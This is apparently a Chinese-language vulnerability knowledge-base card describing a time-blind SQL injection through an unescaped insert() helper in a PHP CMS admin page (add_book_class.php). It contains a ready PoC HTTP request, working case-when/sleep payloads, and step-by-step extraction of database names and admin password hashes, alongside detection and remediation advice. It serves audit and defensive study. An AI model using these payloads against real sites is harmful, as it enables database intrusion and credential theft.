---
id: web-generic-sqli-php-insert-helper-value-timeblind
title: PHP CMS 后台 insert 封装值不转义：任意 POST 字段闭合 INSERT 值列表时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: php-insert-helper-value-concat-timeblind
tags:
- php
- cms
- sqli
- insert
- time-blind
- code-audit
cve: []
severity: high
confidence: high
affected_versions: v1.9（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1197
  verified_at: '2026-12-13T23:41:28+08:00'
  notes: 已对照原文与8张图片核对，insert封装值拼接、case when sleep时间盲注payload与原文一致；affected_versions按原文标题v1.9填写
url: /docs/web/generic/sqli/web-generic-sqli-php-insert-helper-value-timeblind/
draft: false
kb_aliases:
- insert 封装函数 SQL 注入
- INSERT 值拼接盲注
- 后台添加分类注入
- add_book_class.php 注入
- case when sleep 时间盲注
- 只包裹引号不转义
---

## 一句话结论

后台功能把 `$_POST` 字段原样放进数组交给通用 `insert($tableName, $columns)` 封装，封装函数对每个值仅用单引号包裹、不做任何转义就拼成 `INSERT INTO $tableName(列) VALUES(值)`；在 `title` 中提交 `',case when (ascii(mid((database()),1,1))<127) then sleep(5) else 1 end)#` 即可闭合字符串，用 case-when 控制 sleep 实现时间盲注，`c_order` 等同表字段同样可注入。

## 原理

- **source**：后台添加图书分类接口 `add_book_class.php?act=ok` 直接把 `$_POST['title']`、`$_POST['c_order']` 放入 `$siteinfo` 数组，入口处没有任何过滤。
- **sink**：`Libs/Class/mysql.class.php` 的 `insert()` 遍历数组，把每个值写成 `"'".$value."'"` 后用逗号连接，再拼成 `INSERT INTO $tableName($columnName) VALUES($columnValue)` 执行。封装只负责拼接、不负责转义，单引号直接闭合 SQL 字符串。
- **为什么成立**：开发者把“安全”责任交给 insert 封装，但封装只包裹引号；参数名（列名）来自代码内固定数组键，看似安全，而参数值完全来自请求，信任边界画错。
- **注入形态**：`title=',case when (ascii(mid((database()),1,1))<127) then (sleep(5)) else (1) end)#` 使 SQL 变为
  `INSERT INTO xycms_book_class(title,c_order) VALUES('',case when (...) then sleep(5) else 1 end)#','1')`，
  `#` 注释掉尾部 `','1')`；条件为真时页面延迟约 5 秒。
- **盲注可行性**：插入语句不回显数据，但时间差可观测，配合 ascii+mid+二分即可逐字符读库名、表名、管理员口令等；不需要错误回显。
- **前置**：该入口位于后台，需要管理员会话（原文使用登录后的 PHPSESSID 直接提交）。

## 触发条件

- 目标为存在同款 `insert()` 值拼接封装的版本（原文审计对象 v1.9），且后台功能可访问（需登录后台或已有管理员会话/可 CSRF）。
- 数据库为 MySQL（`case when`、`sleep`、`#` 注释可用）。
- 注入结果可通过响应时间观察（布尔差异或报错回显非必需）。

## 利用步骤

1. 登录后台（验证码可人工或 OCR 识别），拿到有效会话 Cookie。
2. 正常提交一次分类，确认请求为 `POST /system/add_book_class.php?act=ok`，参数 `title`、`c_order`。
3. 在 `title` 放入 `',case when (1=1) then sleep(5) else 1 end)#` 确认延迟；换成 `1=2` 确认无延迟。
4. 用 `ascii(mid((database()),i,1))<mid` 的二分脚本逐字符猜解库名（先猜 `length(database())`）。
5. 按同样方式读取 information_schema 表名、admin_user 表中的账号口令哈希，或把条件换成任意子查询。

## PoC

```http
POST /system/add_book_class.php?act=ok HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
Content-Type: application/x-www-form-urlencoded

title=',case when (ascii(mid((database()),1,1))<127) then (sleep(5)) else (1) end)#&c_order=1
```

二分猜解逻辑（示意）：对每个位置 i，令 mid=(left+right)//2，提交
`',case when (ascii(mid((database()),i,1))<mid) then (sleep(3)) else (1) end)#`，
响应耗时大于阈值则 right=mid，否则 left=mid，直至收敛得到该字符。

## 变体与关联

- 同一封装通常被大量 insert/update/delete 调用（原文小结称该 CMS 还有多处以 insert/update/delete 拼接为源的注入点），换任意可控字段即可复用同一 payload 形态。
- 布尔/报错改造：`case when (cond) then 1 else 0 end` 观察插入成功与否；错误回显开启时可换 `extractvalue`/`updatexml`。
- 关联：[[web-generic-sqli-foru-cms-arr-insert-value-filter-no-quote-escape]]（同为写入 helper 拼接，但入口是弱过滤函数不转义引号）；[[web-generic-sqli-lmxcms-insert-column-key-values-injection]]（问题在列名/键名注入，本卡在值侧）；[[web-generic-sqli-jizhicms-comment-add-id-field-insert]]（字段白名单遗漏 id 导致 INSERT 值注入）。
- 边界：后台入口需认证、封装改为参数化/转义、WAF 拦截 `case`/`sleep`/注释符时失效；插入表与目标数据不同库但同实例时仍可跨库子查询读取。

## 检测与防御

- 检测：后台写库参数中出现 `'`、`case when`、`sleep(`、`#`/`--` 等特征；同一后台接口响应时间呈 3~5 秒双峰；审计时 grep 所有 `insert(`/`update(`/`delete(` 封装调用，确认值是否转义。
- 防御：封装层统一使用 PDO 预处理/参数绑定，或至少对值 `mysqli_real_escape_string`/`PDO::quote` 并强制类型；列名白名单化；后台接口加 CSRF 防护；生产关闭错误回显、数据库账号最小权限。
